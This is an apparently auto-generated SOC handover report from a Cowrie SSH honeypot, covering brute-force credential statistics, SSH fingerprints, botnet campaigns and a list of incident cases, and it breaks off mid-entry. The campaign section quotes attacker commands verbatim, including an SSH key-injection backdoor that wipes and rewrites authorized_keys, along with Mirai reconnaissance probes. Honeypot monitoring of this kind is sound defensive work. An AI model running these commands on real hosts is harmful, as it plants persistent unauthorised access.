# 🛡 THIR · SOC Shift Handover Report

| Field | Value |
|---|---|
| **Report Date** | 2027-01-01 |
| **Generated At** | 2027-01-01T19:14:56Z |
| **Shift Time** | 19:14 UTC |
| **Honeypot Status** | ✅ HEALTHY |
| **Source** | Cowrie SSH Honeypot · Oracle Cloud HA · Port 2222 |

---

## 📊 Executive Summary

| Metric | Value |
|---|---|
| Total Sessions Captured | **559** |
| Confirmed Threats | **482** |
| False Positives Filtered | **77** (13.8%) |
| Unique Attacker IPs | **376** |
| Countries of Origin | **61** |
| High Severity Cases | **373** |
| Medium Severity Cases | **0** |
| Low Severity Cases | **186** |
| Malware Samples Analyzed | **9** HIGH · **24** MED · 0 empty upload attempt(s) |

---

## 🔑 Credential Intelligence

| Metric | Value |
|---|---|
| Total Auth Attempts | **2293** |
| Unique Credential Pairs | **2065** |
| Unique Usernames | **589** |
| Unique Passwords | **1511** |
| Successful Auth Pairs | **2241** |

**Top Usernames:**

| Username | Attempts |
|---|---|
| `root` | 748 |
| `ubuntu` | 137 |
| `admin` | 109 |
| `user` | 40 |
| `deploy` | 33 |

**Top Passwords:**

| Password | Attempts |
|---|---|
| `123456` | 100 |
| `123` | 63 |
| `1234` | 42 |
| `12345678` | 36 |
| `password` | 28 |

**Top Credential Pairs:**

| Username | Password | Attempts |
|---|---|---|
| `admin` | `vivo12345` | 21 |
| `root` | `admin` | 10 |
| `admin` | `admin` | 8 |
| `admin` | `Admin@1234` | 8 |
| `345gs5662d34` | `345gs5662d34` | 6 |

**⚠️ Successful Auth Pairs (Priority — cross-reference with IR cases):**

| Username | Password | Source IP | Timestamp |
|---|---|---|---|
| `admin` | `vivo12345` | `138.226.239.233` | 2027-01-01T02:57:36 |
| `root` | `temppass` | `10.0.0.73` | 2027-01-01T02:58:57 |
| `root` | `Eks9nZInMCxZ` | `10.0.0.73` | 2027-01-01T02:58:58 |
| `root` | `Hello@123` | `47.236.37.192` | 2027-01-01T02:59:51 |
| `root` | `nDgTTAGxja1P` | `47.236.37.192` | 2027-01-01T02:59:53 |
| `hotel` | `hotel` | `8.219.126.14` | 2027-01-01T03:00:10 |
| `hotel` | `vh98H9RJuose` | `8.219.126.14` | 2027-01-01T03:00:12 |
| `admin` | `admin` | `10.0.0.73` | 2027-01-01T03:02:50 |
| `hr` | `123` | `10.0.0.73` | 2027-01-01T03:03:52 |
| `hr` | `278tJC034CrB` | `10.0.0.73` | 2027-01-01T03:03:54 |
| `admin` | `Admin@1234` | `138.226.239.234` | 2027-01-01T03:04:11 |
| `root` | `water123` | `152.169.164.2` | 2027-01-01T03:07:47 |
| `root` | `fDeF4HjXz0hR` | `152.169.164.2` | 2027-01-01T03:07:49 |
| `root` | `Mouse2025` | `10.0.0.73` | 2027-01-01T03:12:00 |
| `root` | `3aPkHScwFgfK` | `10.0.0.73` | 2027-01-01T03:12:02 |
| `admin` | `vivo12345` | `10.0.0.73` | 2027-01-01T03:14:29 |
| `admin` | `Admin@1234` | `10.0.0.73` | 2027-01-01T03:15:44 |
| `GET /admin/v2/clusters HTTP/1.1` | `Host: 129.80.119.236:23` | `35.210.205.173` | 2027-01-01T03:16:07 |
| `t3 12.1.2` | `AS:2048` | `35.210.205.173` | 2027-01-01T03:16:08 |
| `GET /console/login/LoginForm.jsp HTTP/1.1` | `Host: 129.80.119.236:23` | `35.210.205.173` | 2027-01-01T03:16:09 |
_… 2221 more successful pair(s) in credentials.json_

---

## 🖥 SSH Fingerprint Intelligence

| Metric | Value |
|---|---|
| Total Sessions Parsed | **559** |
| Sessions with Fingerprint | **32** |
| Unique HASSH Fingerprints | **32** |

**Client Family Distribution:**

| Client Family | Sessions |
|---|---|
| OpenSSH | 226 |
| Go SSH scanner | 151 |
| libssh | 10 |
| Unknown | 6 |
| Perl Net::SSH | 3 |

**⚠️ Botnet/Scanner KEX Signatures Detected:**

| HASSH | Signature | Sessions | IPs |
|---|---|---|---|
| `f02b0c462905...` | libssh-based | 185 | 181 |
| `2ec37a7cc8da...` | Mirai/variant | 109 | 4 |
| `f10d721e02a0...` | Modern SSH client | 14 | 14 |
| `7d01d047ace6...` | Mirai/variant | 11 | 2 |
| `16443846184e...` | Generic scanner | 11 | 9 |

**Top Fingerprints:**

| HASSH | Client | Sessions | IPs | Botnet Sig |
|---|---|---|---|---|
| `f02b0c462905...` | OpenSSH | 185 | 181 | libssh-based |
| `2ec37a7cc8da...` | Go SSH scanner | 109 | 4 | Mirai/variant |
| `95420f9d932d...` | OpenSSH | 20 | 16 | — |
| `f10d721e02a0...` | OpenSSH | 14 | 14 | Modern SSH client |
| `7d01d047ace6...` | Go SSH scanner | 11 | 2 | Mirai/variant |
| `16443846184e...` | Go SSH scanner | 11 | 9 | Generic scanner |
| `dd9bcf093c35...` | Unknown | 4 | 4 | Mirai/variant |
| `084386fa7ae5...` | Go SSH scanner | 4 | 3 | Mirai/variant |

---

## ⚔️ Attack Campaign Intelligence

| Metric | Value |
|---|---|
| Total Command Clusters | **124** |
| Campaign Clusters | **3** |
| Highest Severity | **HIGH** |

**Active Campaigns:**

| Campaign | Severity | Sessions | IPs | TTPs |
|---|---|---|---|---|
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 1 | 1 | `T1021.004, T1078, T1082, T1592` |
| **Mirai/IoT Botnet** | 🔴 HIGH | 1 | 1 | `T1082, T1592, T1105, T1059.004` |
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 3 | 3 | `T1021.004, T1078, T1070, T1140` |

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
```
(uname; uname -m; cat /proc/cpuinfo | grep name | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9}'; free -m | grep Mem | awk '{print $2,$3,$4,$5,$6,$7}'; cat /proc/cpuinfo | grep model | grep name | wc -l) | tr '\n' ' '
```
```
uname
```
```
uname -m
```
Source IPs: `61.5.20.23`

**🔴 HIGH · Mirai/IoT Botnet**

> Mirai-family IoT botnet. Executes busybox payloads for DDoS bot recruitment.

Representative commands:
```
enable
```
```
system
```
```
shell
```
```
sh
```
```
cat /proc/mounts; /bin/busybox USVKD
```
Source IPs: `110.136.217.253`

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
Source IPs: `101.47.8.188`, `182.237.13.208`, `67.52.95.38`

---

## 🌐 ASN Cluster Intelligence

| Metric | Value |
|---|---|
| Total IPs Analysed | **376** |
| Unique ASNs | **140** |
| High-Risk ASNs | **104** |
| Anon Infrastructure ASNs | **0** |

**Top Attack ASNs:**

| ASN | Provider | IPs | Risk |
|---|---|---|---|
| `AS0` |  | 84 | HIGH |
| `AS45102` | Alibaba (US) Technology Co., Ltd. | 49 | HIGH |
| `AS4766` | Korea Telecom | 12 | HIGH |
| `AS63949` | Akamai Connected Cloud | 11 | HIGH |
| `AS37963` | Hangzhou Alibaba Advertising Co.,Ltd. | 10 | HIGH |
| `AS31898` | Oracle Corporation | 9 | HIGH |
| `AS14061` | DigitalOcean, LLC | 9 | HIGH |
| `AS213412` | ONYPHE SAS | 8 | LOW |

---

---

## 🚨 Priority Cases — Immediate Attention (353)

> Cases with auth success, command execution, or file downloads.
> Each requires individual review. Never grouped.

### 🔴 HIGH · IR-a355f9b31b0d

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]233` |
| **First Seen** | 2027-01-01 02:57 |
| **Last Seen** | 2027-01-01 02:57 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 02:57:36` | `cowrie.session.connect` |
| `2027-01-01 02:57:36` | `cowrie.client.version` |
| `2027-01-01 02:57:36` | `cowrie.client.kex` |
| `2027-01-01 02:57:36` | `cowrie.login.success` |
| `2027-01-01 02:57:37` | `cowrie.direct-tcpip.request` |
| `2027-01-01 02:57:37` | `cowrie.direct-tcpip.ja4` |
| `2027-01-01 02:57:37` | `cowrie.direct-tcpip.data` |
| `2027-01-01 02:57:37` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]233` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]233` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-3b530e829f20

| Field | Detail |
|---|---|
| **Source IP** | `47.236.37[.]192` |
| **First Seen** | 2027-01-01 02:59 |
| **Last Seen** | 2027-01-01 02:59 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 02:59:50` | `cowrie.session.connect` |
| `2027-01-01 02:59:50` | `cowrie.client.version` |
| `2027-01-01 02:59:50` | `cowrie.client.kex` |
| `2027-01-01 02:59:51` | `cowrie.login.success` |
| `2027-01-01 02:59:53` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `47.236.37[.]192` to AbuseIPDB if not already reported
- [ ] Block `47.236.37[.]192` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-562a02952143

| Field | Detail |
|---|---|
| **Source IP** | `8.219.126[.]14` |
| **First Seen** | 2027-01-01 03:00 |
| **Last Seen** | 2027-01-01 03:00 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 03:00:09` | `cowrie.session.connect` |
| `2027-01-01 03:00:09` | `cowrie.client.version` |
| `2027-01-01 03:00:09` | `cowrie.client.kex` |
| `2027-01-01 03:00:10` | `cowrie.login.success` |
| `2027-01-01 03:00:12` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `8.219.126[.]14` to AbuseIPDB if not already reported
- [ ] Block `8.219.126[.]14` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-07fc3111c6ea

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]234` |
| **First Seen** | 2027-01-01 03:04 |
| **Last Seen** | 2027-01-01 03:04 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 03:04:10` | `cowrie.session.connect` |
| `2027-01-01 03:04:10` | `cowrie.client.version` |
| `2027-01-01 03:04:10` | `cowrie.client.kex` |
| `2027-01-01 03:04:11` | `cowrie.login.success` |
| `2027-01-01 03:04:11` | `cowrie.direct-tcpip.request` |
| `2027-01-01 03:04:11` | `cowrie.direct-tcpip.ja4` |
| `2027-01-01 03:04:11` | `cowrie.direct-tcpip.data` |
| `2027-01-01 03:04:11` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]234` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]234` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-ca6dfa5bceaf

| Field | Detail |
|---|---|
| **Source IP** | `152.169.164[.]2` |
| **First Seen** | 2027-01-01 03:07 |
| **Last Seen** | 2027-01-01 03:07 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 03:07:46` | `cowrie.session.connect` |
| `2027-01-01 03:07:46` | `cowrie.client.version` |
| `2027-01-01 03:07:47` | `cowrie.client.kex` |
| `2027-01-01 03:07:47` | `cowrie.login.success` |
| `2027-01-01 03:07:49` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `152.169.164[.]2` to AbuseIPDB if not already reported
- [ ] Block `152.169.164[.]2` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-589061ebf880

| Field | Detail |
|---|---|
| **Source IP** | `35.210.205[.]173` |
| **First Seen** | 2027-01-01 03:16 |
| **Last Seen** | 2027-01-01 03:16 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `Accept: application/json, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 03:16:07` | `cowrie.session.connect` |
| `2027-01-01 03:16:07` | `cowrie.login.success` |
| `2027-01-01 03:16:08` | `cowrie.session.params` |
| `2027-01-01 03:16:08` | `cowrie.command.input` |
| `2027-01-01 03:16:08` | `cowrie.command.failed` |
| `2027-01-01 03:16:08` | `cowrie.command.input` |
| `2027-01-01 03:16:08` | `cowrie.command.failed` |
| `2027-01-01 03:16:08` | `cowrie.command.input` |
| `2027-01-01 03:16:08` | `cowrie.log.closed` |
| `2027-01-01 03:16:08` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.205[.]173` to AbuseIPDB if not already reported
- [ ] Block `35.210.205[.]173` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-2cc87ea693d9

| Field | Detail |
|---|---|
| **Source IP** | `103.176.79[.]139` |
| **First Seen** | 2027-01-01 03:16 |
| **Last Seen** | 2027-01-01 03:16 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 03:16:08` | `cowrie.session.connect` |
| `2027-01-01 03:16:08` | `cowrie.client.version` |
| `2027-01-01 03:16:08` | `cowrie.client.kex` |
| `2027-01-01 03:16:10` | `cowrie.login.success` |
| `2027-01-01 03:16:12` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `103.176.79[.]139` to AbuseIPDB if not already reported
- [ ] Block `103.176.79[.]139` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-039815f69c6b

| Field | Detail |
|---|---|
| **Source IP** | `35.210.205[.]173` |
| **First Seen** | 2027-01-01 03:16 |
| **Last Seen** | 2027-01-01 03:16 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `HL:19` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 03:16:08` | `cowrie.session.connect` |
| `2027-01-01 03:16:08` | `cowrie.login.success` |
| `2027-01-01 03:16:09` | `cowrie.session.params` |
| `2027-01-01 03:16:09` | `cowrie.command.input` |
| `2027-01-01 03:16:09` | `cowrie.command.failed` |
| `2027-01-01 03:16:09` | `cowrie.command.input` |
| `2027-01-01 03:16:10` | `cowrie.log.closed` |
| `2027-01-01 03:16:10` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.205[.]173` to AbuseIPDB if not already reported
- [ ] Block `35.210.205[.]173` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-3fae28270892

| Field | Detail |
|---|---|
| **Source IP** | `35.210.205[.]173` |
| **First Seen** | 2027-01-01 03:16 |
| **Last Seen** | 2027-01-01 03:16 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: nerva/1.0, Accept-Encoding: gzip` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 03:16:09` | `cowrie.session.connect` |
| `2027-01-01 03:16:09` | `cowrie.login.success` |
| `2027-01-01 03:16:09` | `cowrie.session.params` |
| `2027-01-01 03:16:09` | `cowrie.command.input` |
| `2027-01-01 03:16:09` | `cowrie.command.failed` |
| `2027-01-01 03:16:09` | `cowrie.command.input` |
| `2027-01-01 03:16:09` | `cowrie.command.failed` |
| `2027-01-01 03:16:09` | `cowrie.command.input` |
| `2027-01-01 03:16:10` | `cowrie.log.closed` |
| `2027-01-01 03:16:10` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.205[.]173` to AbuseIPDB if not already reported
- [ ] Block `35.210.205[.]173` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-23ab19c0e3f1

| Field | Detail |
|---|---|
| **Source IP** | `35.210.205[.]173` |
| **First Seen** | 2027-01-01 03:16 |
| **Last Seen** | 2027-01-01 03:16 |
| **Session Duration** | 5s |
| **Login Attempts** | 2 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 03:16:10` | `cowrie.session.connect` |
| `2027-01-01 03:16:10` | `cowrie.login.success` |
| `2027-01-01 03:16:10` | `cowrie.login.success` |
| `2027-01-01 03:16:10` | `cowrie.session.params` |
| `2027-01-01 03:16:15` | `cowrie.log.closed` |
| `2027-01-01 03:16:15` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.205[.]173` to AbuseIPDB if not already reported
- [ ] Block `35.210.205[.]173` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-5f709ac3dac5

| Field | Detail |
|---|---|
| **Source IP** | `35.210.205[.]173` |
| **First Seen** | 2027-01-01 03:16 |
| **Last Seen** | 2027-01-01 03:16 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: nerva/1.0, Content-Length: 399, Content-Type: text/xml; charset=utf-8, Soapaction: , Accept-Encoding: gzip` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 03:16:15` | `cowrie.session.connect` |
| `2027-01-01 03:16:15` | `cowrie.login.success` |
| `2027-01-01 03:16:16` | `cowrie.session.params` |
| `2027-01-01 03:16:16` | `cowrie.command.input` |
| `2027-01-01 03:16:16` | `cowrie.command.failed` |
| `2027-01-01 03:16:16` | `cowrie.command.input` |
| `2027-01-01 03:16:16` | `cowrie.command.failed` |
| `2027-01-01 03:16:16` | `cowrie.command.input` |
| `2027-01-01 03:16:16` | `cowrie.command.failed` |
| `2027-01-01 03:16:16` | `cowrie.command.input` |
| `2027-01-01 03:16:16` | `cowrie.command.failed` |
| `2027-01-01 03:16:16` | `cowrie.command.input` |
| `2027-01-01 03:16:16` | `cowrie.command.failed` |
| `2027-01-01 03:16:16` | `cowrie.command.input` |
| `2027-01-01 03:16:16` | `cowrie.command.input` |
| … | _12 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `35.210.205[.]173` to AbuseIPDB if not already reported
- [ ] Block `35.210.205[.]173` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-3d98efbcd1d8

| Field | Detail |
|---|---|
| **Source IP** | `51.107.188[.]173` |
| **First Seen** | 2027-01-01 03:19 |
| **Last Seen** | 2027-01-01 03:19 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 03:19:05` | `cowrie.session.connect` |
| `2027-01-01 03:19:05` | `cowrie.client.version` |
| `2027-01-01 03:19:05` | `cowrie.client.kex` |
| `2027-01-01 03:19:06` | `cowrie.login.success` |
| `2027-01-01 03:19:07` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `51.107.188[.]173` to AbuseIPDB if not already reported
- [ ] Block `51.107.188[.]173` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-10da755238c2

| Field | Detail |
|---|---|
| **Source IP** | `47.237.146[.]222` |
| **First Seen** | 2027-01-01 03:24 |
| **Last Seen** | 2027-01-01 03:24 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 03:24:03` | `cowrie.session.connect` |
| `2027-01-01 03:24:03` | `cowrie.client.version` |
| `2027-01-01 03:24:03` | `cowrie.client.kex` |
| `2027-01-01 03:24:04` | `cowrie.login.success` |
| `2027-01-01 03:24:06` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `47.237.146[.]222` to AbuseIPDB if not already reported
- [ ] Block `47.237.146[.]222` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-4b588adbd4c3

| Field | Detail |
|---|---|
| **Source IP** | `35.206.155[.]5` |
| **First Seen** | 2027-01-01 03:29 |
| **Last Seen** | 2027-01-01 03:29 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `Accept: application/json, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 03:29:36` | `cowrie.session.connect` |
| `2027-01-01 03:29:36` | `cowrie.login.success` |
| `2027-01-01 03:29:36` | `cowrie.session.params` |
| `2027-01-01 03:29:36` | `cowrie.command.input` |
| `2027-01-01 03:29:36` | `cowrie.command.failed` |
| `2027-01-01 03:29:36` | `cowrie.command.input` |
| `2027-01-01 03:29:36` | `cowrie.command.failed` |
| `2027-01-01 03:29:36` | `cowrie.command.input` |
| `2027-01-01 03:29:36` | `cowrie.log.closed` |
| `2027-01-01 03:29:36` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.206.155[.]5` to AbuseIPDB if not already reported
- [ ] Block `35.206.155[.]5` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-f3524e0367ad

| Field | Detail |
|---|---|
| **Source IP** | `47.236.30[.]177` |
| **First Seen** | 2027-01-01 03:32 |
| **Last Seen** | 2027-01-01 03:32 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 03:32:30` | `cowrie.session.connect` |
| `2027-01-01 03:32:30` | `cowrie.client.version` |
| `2027-01-01 03:32:30` | `cowrie.client.kex` |
| `2027-01-01 03:32:32` | `cowrie.login.success` |
| `2027-01-01 03:32:34` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `47.236.30[.]177` to AbuseIPDB if not already reported
- [ ] Block `47.236.30[.]177` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-17362c52165b

| Field | Detail |
|---|---|
| **Source IP** | `124.222.73[.]147` |
| **First Seen** | 2027-01-01 03:35 |
| **Last Seen** | 2027-01-01 03:35 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 03:35:06` | `cowrie.session.connect` |
| `2027-01-01 03:35:06` | `cowrie.client.version` |
| `2027-01-01 03:35:06` | `cowrie.client.kex` |
| `2027-01-01 03:35:07` | `cowrie.login.success` |
| `2027-01-01 03:35:09` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `124.222.73[.]147` to AbuseIPDB if not already reported
- [ ] Block `124.222.73[.]147` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-94db8545d2a7

| Field | Detail |
|---|---|
| **Source IP** | `47.237.81[.]15` |
| **First Seen** | 2027-01-01 03:39 |
| **Last Seen** | 2027-01-01 03:39 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 03:39:28` | `cowrie.session.connect` |
| `2027-01-01 03:39:28` | `cowrie.client.version` |
| `2027-01-01 03:39:28` | `cowrie.client.kex` |
| `2027-01-01 03:39:30` | `cowrie.login.success` |
| `2027-01-01 03:39:31` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `47.237.81[.]15` to AbuseIPDB if not already reported
- [ ] Block `47.237.81[.]15` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-47d0a8a42e04

| Field | Detail |
|---|---|
| **Source IP** | `47.111.187[.]65` |
| **First Seen** | 2027-01-01 03:49 |
| **Last Seen** | 2027-01-01 03:49 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 03:49:20` | `cowrie.session.connect` |
| `2027-01-01 03:49:20` | `cowrie.client.version` |
| `2027-01-01 03:49:20` | `cowrie.client.kex` |
| `2027-01-01 03:49:22` | `cowrie.login.success` |
| `2027-01-01 03:49:24` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `47.111.187[.]65` to AbuseIPDB if not already reported
- [ ] Block `47.111.187[.]65` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-b93e51d42fb7

| Field | Detail |
|---|---|
| **Source IP** | `35.210.231[.]84` |
| **First Seen** | 2027-01-01 03:53 |
| **Last Seen** | 2027-01-01 03:53 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `Accept: application/json, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 03:53:41` | `cowrie.session.connect` |
| `2027-01-01 03:53:41` | `cowrie.login.success` |
| `2027-01-01 03:53:42` | `cowrie.session.params` |
| `2027-01-01 03:53:42` | `cowrie.command.input` |
| `2027-01-01 03:53:42` | `cowrie.command.failed` |
| `2027-01-01 03:53:42` | `cowrie.command.input` |
| `2027-01-01 03:53:42` | `cowrie.command.failed` |
| `2027-01-01 03:53:42` | `cowrie.command.input` |
| `2027-01-01 03:53:42` | `cowrie.log.closed` |
| `2027-01-01 03:53:42` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.231[.]84` to AbuseIPDB if not already reported
- [ ] Block `35.210.231[.]84` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-525a57b3fb80

| Field | Detail |
|---|---|
| **Source IP** | `89.163.214[.]110` |
